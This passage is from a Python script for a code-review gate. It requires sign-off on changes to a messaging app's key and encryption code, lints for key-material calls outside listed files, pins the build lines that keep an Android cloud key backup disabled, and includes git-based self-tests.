    "code_was_compared", "people_say", "accept_card", "write_contacts", "by_hand", "set_over", "set_not_recorded", "set_mine",
    # notes_core::note_format::self_note
    "SelfNoteKey", "seal_self_note", "open_self_note", "PrivateText",
    # notes_core::note_format::xwing, own_cards, contact_note, inner, sender
    "XWingKey", "ProofKey", "CardKeys", "AllCardKeys", "OwnCards", "ContactsKey", "SentNoteKey", "open_received_note",
    "count_open_received_note",
    "open_sent_note", "SenderCard", "ReceivedNote",
    # notes_core::note_format::walk, signed, sender, contact, own_cards: a proof, or a verdict about a sender
    "WalkEnd", "NotSigned", "ShownSender", "taken_over", "tag_still_counts", "PromiseSetting",
    # the bip39 and bitcoin crates' own types
    "Mnemonic", "Xpriv",
)

# More terms, for Rust: naming the keychain, the platform modules behind it or the boot_keys entry points,
# reading a KeyState field, copying key fields out of an identity, activating a key. `\s*` around `::` and
# `.` because rustfmt splits a long path or chain over lines. `r#name` is searched as `name` (rust_key_calls).
KEY_CALL_TERMS_RS = re.compile("|".join([
    KEY_CALL_TERMS.pattern,
    r"\bkeychain\b",
    r"\bgraffito_platform\b",
    r"\bdata_protection\s*::",
    r"\bboot_keys\b",
    r"\bkeys\s*\.\s*(?:%s)\b" % "|".join(KEY_STATE_FIELDS),
    r"enc_key|leaf_secret|clone_fields|app_key_env",
    r"\bactivate\b",
    r"\bderive_leaf_value\b|\bparse_key_material\b|_for_test\b",
    # the active identity's keys
    r"\bmlkem_root\b|\bexpect_full\b|\bIdentityKeys\b|\bMlKemKeypair\b",
    r"\bkeypair\s*\(|::\s*keypair\b|\breceive_(?:keypair|secrets)\b|\bmlkem_secrets_for\b",
    # as a method call, and as a path, called or not (`let f = AppIdentity::full;`), but not the module path
    # `crate::secret::Secret`
    r"\.\s*(?:secret|full|seed|expanded_secret)\s*(?:\(|::)",
    r"::\s*(?:secret|full|seed|expanded_secret)\b(?!\s*::\s*[\w{*])",
    r"\bKeyState\s*\{",
    # the seedqr module by name, however it is imported or renamed (`x.seedqr` and "a.seedqr-b" are not it).
    # A path into it is a hit after any character: `0..seedqr::decode(p)` has a dot before it too.
    r"\bseedqr\s*::|(?<![\w.])seedqr\b",
    # passphrase::generate: called or imported by path, in a brace import, through a glob, or through a renamed
    # module. The module's other names (`passphrase::MlKemLevel`) are free. The brace term reads on to the next `;`, so
    # a `generate` imported from another module in the same `use` is a false alarm: bounding it to its own closing
    # brace lets a brace in a comment hide the name.
    r"\bpassphrase\s*::\s*(?:generate\b|\*|\{[^;]*?(?:\bgenerate\b|\*|\bself\s+as\b))",
    r"\bpassphrase\s+as\s+\w+\s*[;,}]",
    # the cloud backup's fields in config.json, in code or as the name of a value
    r"\bkey_backup_\w+|\bkey_cloud_backup\b",
    # a card is accepted for a contact: for it a private note is sealed
    r"\bContacts\s*(?:>\s*)?::\s*accept\b|\b(?:people|contacts)\s*\.\s*accept\s*\(",
    r"\b(?:%s)\b" % "|".join(KEY_NAMES_RS),
]))

# The driver's way to the keys: these exact lines and calls, each AT MOST ONCE in the file, and only in
# DRIVER_FILE. The entry points live in the listed app/boot_keys.rs and return nothing secret. Every other
# mention of boot_keys (a second call, another name or argument, an alias, a brace or glob import) is a
# problem there, and any mention is one in another unlisted file.
DRIVER_FILE = "graffito-shell/src/driver.rs"
DRIVER_BOOT_KEYS = [re.compile(r"(?m)^%s$" % re.escape(line)) for line in (
    "use crate::app::boot_keys;",
    "pub use crate::app::boot_keys::KEYCHAIN_WORKER_FAILED;",
)] + [re.compile(r"(?<![\w:.#])" + re.escape(call)) for call in (
    "boot_keys::boot_identity_from_env(st)",
    "boot_keys::unlock_saved(ctx, st.asks_to_unlock())",
    "boot_keys::probe_saved(ctx)",
    "boot_keys::sync_status(ctx)",
    "boot_keys::unlock_gated(ctx)",
    "boot_keys::watch_icloud(&ctx.poster)",
    "boot_keys::forget_icloud_target()",
)]


def _comment_only(line):
    t = line.lstrip()
    return t.startswith("//")


def _rust_code(line):
    """`line` without a whole-line `//` comment. A line that starts with `//` can also be the last line of a
    block comment or of a string, with code after it, so what follows the first `*/` or `"` is kept."""
    if not _comment_only(line):
        return line
    m = re.search(r'\*/|"', line)
    return line[m.end():] if m else ""


def key_state_fields(text):
    """The field names `struct KeyState` declares in `text`, whatever their visibility or layout."""
    m = re.search(r"\bstruct KeyState \{(.*?)\n\}", text, re.S)
    if not m:
        return set()
    body = re.sub(r"/\*.*?\*/|//[^\n]*", " ", m.group(1), flags=re.S).replace("->", " ")
    n = 1
    while n:  # types, attributes and visibilities: drop what is bracketed, innermost first
        body, n = re.subn(r"<[^<>]*>|\([^()]*\)|\[[^\[\]]*\]|\{[^{}]*\}", " ", body)
    return set(re.findall(r"(?<![\w:])(\w+)\s*:(?!:)", body))


def rust_key_calls(path, text):
    """[(line number, term)], one per line, of the key calls in an unlisted Rust file. Strings, block comments,
    trailing comments and cfg(test) blocks are searched like code: a false alarm, never a hidden line."""
    code = "\n".join(_rust_code(l) for l in text.split("\n"))
    if path == DRIVER_FILE:
        for allowed in DRIVER_BOOT_KEYS:
            code = allowed.sub(lambda m: " " * len(m.group(0)), code, count=1)
    # `r#name` is the same name to the compiler, so the terms see it without the `r#`.
    code = re.sub(r"\br#(?=[A-Za-z_])", "", code)
    # The second pass drops comments inside a path or chain (`st.keys /* x */ .material`). It only adds hits.
    bare = re.sub(r"/\*.*?\*/|//[^\n]*", lambda m: re.sub(r"[^\n]", " ", m.group(0)), code, flags=re.S)
    hits = {}
    for t in (code, bare):
        for m in KEY_CALL_TERMS_RS.finditer(t):
            hits.setdefault(t.count("\n", 0, m.start()) + 1, re.sub(r"\s+", " ", m.group(0)))
    return sorted(hits.items())


def key_call_lint(root, say=print, generated=GENERATED):
    """Key calls (KEY_CALL_TERMS, and in Rust KEY_CALL_TERMS_RS) in non-test production sources that are not
    on the key list. Every such hit is a problem; there is no per-line exemption, except the driver's own
    entry-point calls (DRIVER_BOOT_KEYS). Lines that start with `//` are skipped; a block comment and a trailing comment are not (`*slot = load…` is code), so a code line that only mentions a call fails closed.
    Returns the number of problems."""
    pats = load_patterns(os.path.join(root, "scripts", "key-paths.txt"))
    out = git(root, "ls-files", "-z", check=False)
    if out.returncode != 0:
        raise Fatal("git ls-files failed: %s" % out.stderr.strip())
    files = [f for f in out.stdout.split("\0") if f and f not in generated and f.endswith(KEY_CALL_EXTS)
             and not is_test_source(f)]
    bad = 0
    for f in files:
        try:
            with open(os.path.join(root, f), encoding="utf-8", errors="replace") as fh:
                text = fh.read()
        except OSError as e:
            say("key-call: tracked file cannot be read (%s), so it was not checked: %s" % (e.strerror or type(e).__name__, f))
            bad += 1
            continue
        if is_key_path(f, pats):
            continue
        if f.endswith(".rs"):
            hits = rust_key_calls(f, text)
        else:
            found = ((n, KEY_CALL_TERMS.search(line)) for n, line in enumerate(text.split("\n"), 1) if not _comment_only(line))
            hits = [(n, m.group(0)) for n, m in found if m]
        for n, term in hits:
            say("key-call: %s:%d: %s in a file not on the key list" % (f, n, term))
            bad += 1
    say("key-call lint: %d production files checked, %d problems" % (len(files), bad))
    return bad


# The switch of Android's cloud backup of the key, which is off. It is a few lines in build files that are not on the
# key list as a whole, so those lines are pinned here instead: every line of code that names it, in the file's order.
# This file is on the list, so whoever changes one of them, or adds one anywhere, needs a key review for the pin.
SWITCH_TERMS = re.compile(r"(?i:block.?store)|verifyNoTestHooksRelease|--all-features")
# Its variables in the two shell scripts.
SWITCH_TERMS_SH = re.compile(SWITCH_TERMS.pattern + r"|\bBLOCK\b|\bblock_(?:lib|app)\b")
SWITCH_LINES = {
    "graffito-platform/Cargo.toml": (
        r'''block-store = []''',
    ),
    "graffito-ffi/Cargo.toml": (
        r'''block-store = ["graffito-platform/block-store"]''',
    ),
    "android/native/app/build.gradle.kts": (
        r'''val blockStore = providers.gradleProperty("graffito.blockStore").orNull == "true"''',
        r'''sourceSets.getByName(if (blockStore) "main" else "test").kotlin.srcDir("src/blockStoreCore/java")''',
        r'''if (blockStore) {''',
        r'''sourceSets.getByName("main").kotlin.srcDir("src/blockStore/java")''',
        r'''sourceSets.getByName("androidTest").kotlin.srcDir("src/androidTestBlockStore/java")''',
        r'''if (blockStore) {''',
        r'''implementation(libs.play.services.auth.blockstore)''',
        r'''val verifyNoTestHooksRelease by tasks.registering {''',
        r'''description = "Fails if a jniLibs .so contains the graffito-ffi test-hooks marker, or with Block Store on."''',
        r'''val blockStoreOn = blockStore''',
        r'''inputs.property("blockStore", blockStoreOn)''',
        r'''if (blockStoreOn) throw GradleException("Release build refused: the property graffito.blockStore is on.")''',
        r'''val blockStoreLibs = with("com/byteapps/graffito/platform/BlockStoreBridge")''',
        r'''if (blockStoreLibs.isNotEmpty()) throw GradleException("Release build refused: the .so has the block-store feature.")''',
        r'''dependsOn(verifyNoTestHooksRelease)''',
    ),
    "android/native/gradle/libs.versions.toml": (
        r'''playServicesAuthBlockstore = "16.4.0"''',
        r'''play-services-auth-blockstore = { module = "com.google.android.gms:play-services-auth-blockstore", version.ref = "playServicesAuthBlockstore" }''',
    ),
    "scripts/build-bridge.sh": (
        r'''DO_APPLE=0; DO_ANDROID=0; CHECK=0; HOOKS=0; CONTRACT=0; BLOCK=0''',
        r'''--block-store) BLOCK=1 ;;''',
        r'''if [ $BLOCK = 1 ] && { [ $DO_ANDROID = 0 ] || [ $DO_APPLE = 1 ] || [ "$CHECK$HOOKS" = 00 ]; }; then''',
        r'''echo "--block-store needs --android alone, with --check or --test-hooks" >&2''',
        r'''if [ $BLOCK = 1 ]; then FEAT="$FEAT --features block-store"; fi''',
        r'''if grep -aqF "com/byteapps/graffito/platform/BlockStoreBridge" "$SO"; then HAS=1; else HAS=0; fi''',
        r'''if [ "$HAS" != "$BLOCK" ]; then''',
        r'''echo "FAIL: $SO has the Block Store code=$HAS but --block-store=$BLOCK requested" >&2''',
    ),
    "scripts/native-verify.sh": (
        r'''local block_lib=() block_app=()''',
        r'''if [ "${NATIVE_VERIFY_BLOCK_STORE:-0}" = 1 ]; then block_lib=(--block-store); block_app=(-Pgraffito.blockStore=true); fi''',
        r'''scripts/build-bridge.sh --android --test-hooks ${block_lib[@]+"${block_lib[@]}"} || return 1''',
        r'''( cd android/native && ANDROID_SERIAL="$serial" ./gradlew --console=plain ${block_app[@]+"${block_app[@]}"} ${sub[@]+"${sub[@]}"} ${node_args[@]+"${node_args[@]}"} :app:connectedDebugAndroidTest ) || rc=$?''',
    ),
    "scripts/host-check.sh": (
        r'''"cargo test -p graffito-platform --features block-store"''',
    ),
}


# Lines that make a pinned line work but do not name the switch: what the release guard is attached to, how it looks
# into the .so, and that the script stops. Each run of code lines (comments and blank lines left out) is in its file
# once, with nothing in between. Each holds a line of SWITCH_LINES, so it cannot move away from it.
# A run that stands there and does nothing: DEAD_CODE refuses the ways that show in one line. Not seen: code that
# is never reached for another reason (a condition that cannot be true, an exit or a return further up, a function
# that nobody calls, a quoted shell text over several lines). Telling that takes a parser, or the reviewer.
SWITCH_RUNS = {
    "android/native/app/build.gradle.kts": (
        (
            r'''if (blockStoreOn) throw GradleException("Release build refused: the property graffito.blockStore is on.")''',
            r'''fun with(text: String): List<File> {''',
            r'''val marker = text.toByteArray(Charsets.US_ASCII)''',
            r'''return libs.files.filter { f ->''',
            r'''val b = f.readBytes()''',
            r'''(0..b.size - marker.size).any { i -> marker.indices.all { b[i + it] == marker[it] } }''',
            r'''}''',
            r'''}''',
            r'''val blockStoreLibs = with("com/byteapps/graffito/platform/BlockStoreBridge")''',
        ),
        (
            r'''tasks.configureEach {''',
            r'''if (name.contains("Release") &&''',
            r'''(name.startsWith("merge") || name.startsWith("package") || name.startsWith("assemble") ||''',
            r'''name.startsWith("bundle") || name.startsWith("strip") || name.startsWith("pre"))''',
            r''') {''',
            r'''dependsOn(verifyNoTestHooksRelease)''',
        ),
    ),
    "scripts/build-bridge.sh": (
        (
            r'''echo "--block-store needs --android alone, with --check or --test-hooks" >&2''',
            r'''exit 2''',
            r'''fi''',
        ),
        (
            r'''echo "FAIL: $SO has the Block Store code=$HAS but --block-store=$BLOCK requested" >&2''',
            r'''rm -f "$SO"; [ $CHECK = 0 ] && rm -f "$OUT/.graffito-ffi-mode"''',
            r'''exit 1''',
            r'''fi''',
        ),
    ),
}


# In a file with runs: a block comment (its end, which a glob like "**/*.so" has too, but with a * after it), a raw string, a here
# document, and a branch on the word false.
DEAD_CODE = re.compile(r'''\*/(?!\*)|"""|<<|\b(?:if|elif|while)[\s(!\[]*(?:/(?:usr/)?bin/)?false\b|\bif\b[\s({]*!\s*true\b''')


def missing_runs(path, text, runs):
    """The first line of each run of `runs` that is not in the code of `text` exactly once, unbroken."""
    slashes = path.endswith((".kts", ".gradle"))
    code = [l.strip() for l in text.split("\n") if l.strip() and not (_rust_code(l).strip() == "" if slashes else l.lstrip().startswith("#"))]
    return [run[0] for run in runs if sum(tuple(code[i:i + len(run)]) == run for i in range(len(code))) != 1]


def switch_lines(path, text):
    """[(line number, stripped line)] of the code in `text` that names the switch. A line that is a comment is
    skipped; a trailing comment is not."""
    terms = SWITCH_TERMS_SH if path.endswith(".sh") else SWITCH_TERMS
    slashes = path.endswith((".kts", ".gradle"))
    hashes = path.endswith((".sh", ".toml", ".yml", ".yaml", ".properties"))
    out = []
    for n, line in enumerate(text.split("\n"), 1):
        code = _rust_code(line) if slashes else "" if hashes and line.lstrip().startswith("#") else line
        if terms.search(code):
            out.append((n, line.strip()))
    return out


def switch_lint(root, say=print, pins=None):
    """Every tracked file that is neither on the key list, nor a source file (the sweep reads those), nor Markdown:
    its lines that name the switch are exactly the pinned ones, and the runs around them are whole. A pinned file is
    read whatever it is, and one that is gone or has another name is a problem. Returns the number of files that differ."""
    pins = SWITCH_LINES if pins is None else pins
    pats = load_patterns(os.path.join(root, "scripts", "key-paths.txt"))
    out = git(root, "ls-files", "-z", check=False)
    if out.returncode != 0:
        raise Fatal("git ls-files failed: %s" % out.stderr.strip())
    bad, seen = 0, set()
    for f in out.stdout.split("\0"):
        if not f or not os.path.isfile(os.path.join(root, f)) or f not in pins and (f.endswith(SWEEP_EXTS + (".md",)) or is_key_path(f, pats)):
            continue
        with open(os.path.join(root, f), "rb") as fh:
            raw = fh.read()
        if b"\0" in raw:
            continue
        text = raw.decode("utf-8", "replace")
        found = switch_lines(f, text)
        want = list(pins.get(f, ()))
        seen.add(f)
        broken = missing_runs(f, text, SWITCH_RUNS.get(f, ()))
        for first in broken:
            say("switch: %s: the lines from this one on are not as in SWITCH_RUNS: %s" % (f, first))
        for n, line in enumerate(text.split("\n"), 1):
            if f in SWITCH_RUNS and DEAD_CODE.search(line):
                broken.append(line)
                say("switch: %s: line %d can turn the lines of SWITCH_RUNS off, and this check cannot tell: %s" % (f, n, line.strip()))
        if [line for _, line in found] == want:
            bad += bool(broken)
            continue
        bad += 1
        extra = next(((n, line) for i, (n, line) in enumerate(found) if i >= len(want) or line != want[i]), None)
        say("switch: %s: %s" % (f, "line %d is not pinned here: %s" % extra if extra else "a pinned line is gone"))
    for f in sorted(set(pins) - seen):
        bad += 1
        say("switch: %s: pinned in SWITCH_LINES, but there is no such text file in git" % f)
    if bad:
        say("switch: the cloud backup's switch changed: SWITCH_LINES in scripts/check-key-review.py has to say so, with a key review")
    return bad


def lint_workflow_file(root):
    """Problems with root's .github/workflows/key-review.yml. A missing (deleted, renamed) workflow is a
    problem, never a skip: deleting the file would otherwise remove the gate and still pass --lint."""
    wf = os.path.join(root, ".github", "workflows", "key-review.yml")
    if not os.path.isfile(wf):
        return [".github/workflows/key-review.yml does not exist"]
    with open(wf, "rb") as f:
        return ["key-review.yml: " + prob for prob in lint_workflow(f.read())]


def lint(root, say=print, pins=None):
    """key-paths.txt against docs/REVIEW.md section 4, and every listed path exists. Returns True when clean."""
    pats = load_patterns(os.path.join(root, "scripts", "key-paths.txt"))
    ok = True
    for p in pats:
        if "*" not in p and not os.path.exists(os.path.join(root, p)):
            say("lint: key-paths.txt lists %s, which does not exist" % p)
            ok = False
    with open(os.path.join(root, "docs", "REVIEW.md")) as f:
        missing, extra = docs_agree(f.read(), pats)
    for p in missing:
        say("lint: %s is in key-paths.txt but not in docs/REVIEW.md section 4" % p)
    for p in extra:
        say("lint: %s is in docs/REVIEW.md section 4 but not in key-paths.txt" % p)
    if missing or extra:
        ok = False
    for prob in lint_workflow_file(root):
        say("lint: " + prob)
        ok = False
    if not os.path.exists(os.path.join(root, "scripts", "key-path-sweep.sh")):
        say("lint: scripts/key-path-sweep.sh does not exist")
        ok = False
    elif sweep(root, say=lambda m: say("lint: " + m)) != 0:
        say("lint: list each file above in key-paths.txt and docs/REVIEW.md section 4, or give it a reasoned line in scripts/key-paths-not-listed.txt")
        ok = False
    if key_call_lint(root, say=lambda m: say("lint: " + m)) != 0:
        say("lint: list each file above in key-paths.txt and docs/REVIEW.md section 4, or move the call into a listed file")
        ok = False
    if switch_lint(root, say=lambda m: say("lint: " + m), pins=pins) != 0:
        ok = False
    if ok:
        say("lint ok: %d key paths, listed alike in key-paths.txt and docs/REVIEW.md" % len(pats))
    return ok


# ---------------------------------------------------------------- self-test

def run_cases(cases, say=print):
    """Run each case; a git failure inside one is a reported failure, not a traceback."""
    failed = []
    for fn in cases:
        try:
            fn()
        except Fatal as e:
            say("FAIL %s (git failed: %s)" % (fn.__name__, e))
            failed.append(fn.__name__)
    return failed


def self_test():
    pats = ["notes-core/", "app-core/src/seedqr.rs", "*.secret"]
    fails = []

    def expect(name, got, want):
        ok = got == want
        print("%-4s %s" % ("ok" if ok else "FAIL", name))
        if not ok:
            fails.append(name)

    expect("pattern: dir prefix", is_key_path("notes-core/src/a.rs", pats), True)
    expect("pattern: exact file", is_key_path("app-core/src/seedqr.rs", pats), True)
    expect("pattern: glob", is_key_path("x/y/a.secret", pats), True)
    expect("pattern: neighbour not matched", is_key_path("notes-core-extra/a.rs", pats), False)
    expect("pattern: other file not matched", is_key_path("app-core/src/store.rs", pats), False)
    shipped = load_patterns()
    expect("key-paths.txt: loads and covers notes-core", is_key_path("notes-core/src/lib.rs", shipped), True)
    fake = "## 4. Key and encryption code\n\nThe paths:\n\n- `a/b.rs`, `c/`\n\n`scripts/key-paths.txt` is the machine-readable form x\n"
    expect("docs_agree: sees a path missing from the doc", docs_agree(fake, ["a/b.rs", "c/", "d/e.rs"]), (["d/e.rs"], []))
    expect("docs_agree: sees a path missing from the list", docs_agree(fake, ["a/b.rs"]), ([], ["c/"]))

    with tempfile.TemporaryDirectory() as tmp:
        counter = [0]

        def new_repo():
            counter[0] += 1
            r = os.path.join(tmp, "r%d" % counter[0])
            os.mkdir(r)
            git(r, "init", "-q", "-b", "main")
            git(r, "config", "user.email", "t@example.com")
            git(r, "config", "user.name", "t")
            git(r, "config", "commit.gpgsign", "false")
            return r

        def commit(r, files, msg="c", trailer=None):
            for p, text in files.items():
                full = os.path.join(r, p)
                os.makedirs(os.path.dirname(full), exist_ok=True)
                with open(full, "w") as f:
                    f.write(text)
            git(r, "add", "-A")
            if trailer:
                msg += "\n\nKey-Review: " + trailer
            git(r, "commit", "-q", "-m", msg)
            return git(r, "rev-parse", "HEAD").stdout.strip()

        def run(r, base="main", head="HEAD"):
            lines = []
            try:
                return check(r, base, head, pats, say=lines.append), "\n".join(lines)
            except Fatal as e:
                return None, str(e)

        def start(extra=None):
            r = new_repo()
            files = {"README": "x", "notes-core/a.rs": "1", "app/b.rs": "1"}
            files.update(extra or {})
            commit(r, files)
            git(r, "checkout", "-q", "-b", "feat")
            return r

        def mv(r, src, dst, text=None):
            os.makedirs(os.path.dirname(os.path.join(r, dst)), exist_ok=True)
            git(r, "mv", src, dst)
            if text is not None:
                with open(os.path.join(r, dst), "w") as f:
                    f.write(text)
            git(r, "add", "-A")
            git(r, "commit", "-q", "-m", "move " + src)

        BODY = "".join("line %d of a longer file\n" % i for i in range(40))

        # Each case is a function; a git failure inside one is a reported failure, not a traceback.
        cases = []

        def case(fn):
            cases.append(fn)
            return fn

        @case
        def scratch_ignores_developer_config():
            # A hostile global config (a failing hooks path) and a failing hook in the
            # scratch repository itself must not reach the scratch commits.
            home = os.path.join(tmp, "home")
            hooks = os.path.join(home, "hooks")
            os.makedirs(hooks)
            with open(os.path.join(hooks, "pre-commit"), "w") as f:
                f.write("#!/bin/sh\nexit 1\n")
            os.chmod(os.path.join(hooks, "pre-commit"), 0o755)
            with open(os.path.join(home, ".gitconfig"), "w") as f:
                f.write("[core]\n\thooksPath = %s\n[commit]\n\tgpgsign = true\n[gpg]\n\tprogram = false\n[core]\n\texcludesFile = %s\n" % (hooks, os.path.join(home, "ignore")))
            with open(os.path.join(home, "ignore"), "w") as f:
                f.write("*\n")
            saved = _GIT_ENV.get("HOME")
            _GIT_ENV["HOME"] = home
            try:
                r = start()
                local = os.path.join(r, ".git", "hooks", "pre-commit")
                with open(local, "w") as f:
                    f.write("#!/bin/sh\nexit 1\n")
                os.chmod(local, 0o755)
                commit(r, {"app/b.rs": "2"})
                tracked = git(r, "ls-files").stdout.split()
            finally:
                if saved is None:
                    _GIT_ENV.pop("HOME", None)
                else:
                    _GIT_ENV["HOME"] = saved
            expect("scratch repos ignore the developer's git config and hooks", "app/b.rs" in tracked, True)

        @case
        def no_key_file():
            r = start()
            commit(r, {"app/b.rs": "2"})
            v, out = run(r)
            expect("no key file: pass", (v, "no key or encryption path changed" in out), (True, True))

        @case
        def key_no_trailer():
            r = start()
            commit(r, {"notes-core/a.rs": "2"})
            v, out = run(r)
            expect("key file, no trailer: fail", (v, "notes-core/a.rs" in out), (False, True))

        @case
        def reviewed_then_trailer():
            r = start()
            k = commit(r, {"notes-core/a.rs": "2"})
            commit(r, {"app/b.rs": "2"}, trailer=k)
            v, out = run(r)
            expect("reviewed commit, trailer in a later commit: pass", v, True)

        @case
        def empty_trailer_commit():
            r = start()
            k = commit(r, {"notes-core/a.rs": "2"})
            git(r, "commit", "-q", "--allow-empty", "-m", "review\n\nKey-Review: " + k)
            v, _ = run(r)
            expect("trailer on an empty commit: pass", v, True)

        @case
        def edit_after_review():
            r = start()
            k = commit(r, {"notes-core/a.rs": "2"})
            commit(r, {"app/b.rs": "2"}, trailer=k)
            commit(r, {"notes-core/a.rs": "3"})
            v, out = run(r)
            expect("edit after review: fail, file named", (v, "  notes-core/a.rs" in out, "review of the current content" in out), (False, True, True))

        @case
        def edit_then_revert():
            r = start()
            k = commit(r, {"notes-core/a.rs": "2"})
            commit(r, {"app/b.rs": "2"}, trailer=k)
            commit(r, {"notes-core/a.rs": "3"})
            commit(r, {"notes-core/a.rs": "2"})
            v, _ = run(r)
            expect("edit after review, then back to the reviewed content: pass", v, True)

        @case
        def two_side_branches():
            # Two reviewed branches merged: no single reviewed commit holds both files, so the merge needs its own.
            r = start()
            git(r, "checkout", "-q", "-b", "side-a")
            ka = commit(r, {"notes-core/a.rs": "A"})
            commit(r, {"app/a.rs": "a"}, trailer=ka)
            git(r, "checkout", "-q", "feat")
            git(r, "checkout", "-q", "-b", "side-b")
            kb = commit(r, {"notes-core/x.rs": "B"})
            commit(r, {"app/x.rs": "b"}, trailer=kb)
            git(r, "checkout", "-q", "feat")
            git(r, "merge", "-q", "--no-edit", "side-a")
            git(r, "merge", "-q", "--no-edit", "side-b")
            v, out = run(r)
            expect("two reviewed side branches merged, merge itself not reviewed: fail", (v, "no single reviewed commit" in out), (False, True))
            m = git(r, "rev-parse", "HEAD").stdout.strip()
            commit(r, {"app/m.rs": "m"}, trailer=m)
            v, out = run(r)
            expect("two reviewed side branches merged, trailer names the merge: pass", v, True)

        @case
        def two_side_branches_one_unreviewed():
            r = start()
            git(r, "checkout", "-q", "-b", "side-a")
            ka = commit(r, {"notes-core/a.rs": "A"})
            commit(r, {"app/a.rs": "a"}, trailer=ka)
            git(r, "checkout", "-q", "feat")
            git(r, "checkout", "-q", "-b", "side-b")
            commit(r, {"notes-core/x.rs": "B"})
            git(r, "checkout", "-q", "feat")
            git(r, "merge", "-q", "--no-edit", "side-a")
            git(r, "merge", "-q", "--no-edit", "side-b")
            v, out = run(r)
            expect("two side branches merged, one unreviewed: fail naming it", (v, "  notes-core/x.rs" in out), (False, True))

        @case
        def base_merged_back_foreign_trailer():
            # Another PR's key change and trailer reach the base; this PR merges the base back.
            r = start()
            k = commit(r, {"notes-core/a.rs": "2"})
            commit(r, {"app/b.rs": "2"}, trailer=k)
            git(r, "checkout", "-q", "main")
            o = commit(r, {"notes-core/o.rs": "other"})
            commit(r, {"app/o.rs": "o"}, trailer=o)
            git(r, "checkout", "-q", "feat")
            git(r, "merge", "-q", "--no-edit", "main")
            v, out = run(r)
            expect("base merged back with another PR's trailer: own review passes, other PR's file not ours",
                   (v, "notes-core/o.rs" in out), (True, False))

        @case
        def foreign_trailer_does_not_launder():
            # The base carries a trailer for content that this PR copies in without a review of its own.
            r = start()
            git(r, "checkout", "-q", "main")
            o = commit(r, {"notes-core/a.rs": "9"})
            commit(r, {"app/o.rs": "o"}, trailer=o)
            commit(r, {"notes-core/a.rs": "1"}, msg="the other PR is reverted")
            git(r, "checkout", "-q", "feat")
            commit(r, {"notes-core/a.rs": "9"}, msg="this PR's own edit")
            git(r, "merge", "-q", "--no-edit", "main")
            v, out = run(r)
            expect("another PR's trailer does not review this PR's edit: fail", (v, "  notes-core/a.rs" in out), (False, True))

        @case
        def base_moved_on():
            r = start()
            k = commit(r, {"notes-core/a.rs": "2"})
            commit(r, {"app/b.rs": "2"}, trailer=k)
            git(r, "checkout", "-q", "main")
            commit(r, {"notes-core/z.rs": "z"}, msg="base moves on")
            git(r, "checkout", "-q", "feat")
            v, out = run(r)
            expect("base moved on in other key files, not merged: pass, diffed from the merge base", (v, "z.rs" in out), (True, False))

        @case
        def rebased_branch():
            # A rebase changes every sha: the trailer names a pre-rebase commit, which is no
            # longer a commit of base..head, so it does not count until a new trailer names the new one.
            r = start()
            k = commit(r, {"notes-core/a.rs": "2"})
            commit(r, {"app/b.rs": "2"}, trailer=k)
            git(r, "checkout", "-q", "main")
            commit(r, {"app/m.rs": "m"}, msg="base moves on")
            git(r, "checkout", "-q", "feat")
            git(r, "rebase", "-q", "main")
            new_k = git(r, "rev-parse", "HEAD~1").stdout.strip()
            v, out = run(r)
            expect("rebased branch, trailer names the pre-rebase sha: fail", (v, new_k != k, "ignored Key-Review trailer" in out), (False, True, True))
            commit(r, {"app/c.rs": "c"}, trailer=new_k)
            v, _ = run(r)
            expect("rebased branch, new trailer names the rebased commit: pass", v, True)

        @case
        def ancient_trailer_cannot_approve_deletion():
            # The first commit has no notes-core/a.rs, so "absent at a reviewed commit" would
            # approve deleting it, if a trailer could name a commit outside base..head.
            r = new_repo()
            first = commit(r, {"README": "x"})
            commit(r, {"notes-core/a.rs": "1", "app/b.rs": "1"})
            git(r, "checkout", "-q", "-b", "feat")
            os.remove(os.path.join(r, "notes-core/a.rs"))
            git(r, "add", "-A")
            git(r, "commit", "-q", "-m", "delete", "-m", "Key-Review: " + first)
            v, out = run(r)
            expect("trailer naming the repo's first commit does not approve a deletion: fail",
                   (v, "  notes-core/a.rs" in out, "ignored Key-Review trailer" in out), (False, True, True))

        @case
        def mixed_versions():
            # Each file matches SOME reviewed commit, but no one reviewed commit holds both.
            r = start({"notes-core/confirm.rs": "v0", "notes-core/compose.rs": "v0"})
            k1 = commit(r, {"notes-core/confirm.rs": "v1"})
            k2 = commit(r, {"notes-core/confirm.rs": "v0", "notes-core/compose.rs": "v2"})
            commit(r, {"app/b.rs": "2"}, trailer=k1)
            commit(r, {"app/b.rs": "3"}, trailer=k2)
            commit(r, {"notes-core/confirm.rs": "v1"})
            v, out = run(r)
            expect("confirm v1 reviewed with compose v0, compose v2 reviewed with confirm v0: fail",
                   (v, "no single reviewed commit" in out), (False, True))
            k3 = git(r, "rev-parse", "HEAD").stdout.strip()
            commit(r, {"app/b.rs": "4"}, trailer=k3)
            v, _ = run(r)
            expect("the combination itself reviewed: pass", v, True)

        @case
        def base_made_the_same_change():
            r = start()
            k = commit(r, {"notes-core/a.rs": "2"})
            commit(r, {"app/b.rs": "2"}, trailer=k)
            git(r, "checkout", "-q", "main")
            commit(r, {"notes-core/a.rs": "2"}, msg="the base lands the same content")
            git(r, "checkout", "-q", "feat")
            v, out = run(r)
            expect("base and PR end with the same content: not a both-sides failure", (v, "changed notes-core/a.rs too" in out), (True, False))

        @case
        def both_sides_changed():
            # GitHub merges the head into the CURRENT base; a key file changed on both sides
            # would merge into content nobody reviewed.
            body_a = BODY.replace("line 3 ", "feat 3 ")
            body_b = BODY.replace("line 30 ", "base 30 ")
            r = start({"notes-core/a.rs": BODY})
            k = commit(r, {"notes-core/a.rs": body_a})
            commit(r, {"app/b.rs": "2"}, trailer=k)
            git(r, "checkout", "-q", "main")
            commit(r, {"notes-core/a.rs": body_b}, msg="base edits the same file")
            git(r, "checkout", "-q", "feat")
            v, out = run(r)
            expect("key file changed on both sides, reviewed on ours: fail, names the file",
                   (v, "main changed notes-core/a.rs too; merge main into the branch" in out), (False, True))
            git(r, "merge", "-q", "--no-edit", "main")
            v, out = run(r)
            expect("base merged in, merged content not reviewed: fail", (v, "review of the current content" in out), (False, True))
            m = git(r, "rev-parse", "HEAD").stdout.strip()
            commit(r, {"app/c.rs": "c"}, trailer=m)
            v, _ = run(r)
            expect("base merged in, trailer names the merged content: pass", v, True)

        @case
        def cutover_exemption():
            expect("cutover: native-ui of this repo into main is exempt", is_cutover("main", "native-ui", "o/r", "o/r"), True)
            expect("cutover: another branch into main is gated", is_cutover("main", "agent/x", "o/r", "o/r"), False)
            expect("cutover: native-ui into another base is gated", is_cutover("native-ui", "native-ui", "o/r", "o/r"), False)
            expect("cutover: a fork's native-ui into main is gated", is_cutover("main", "native-ui", "evil/r", "o/r"), False)
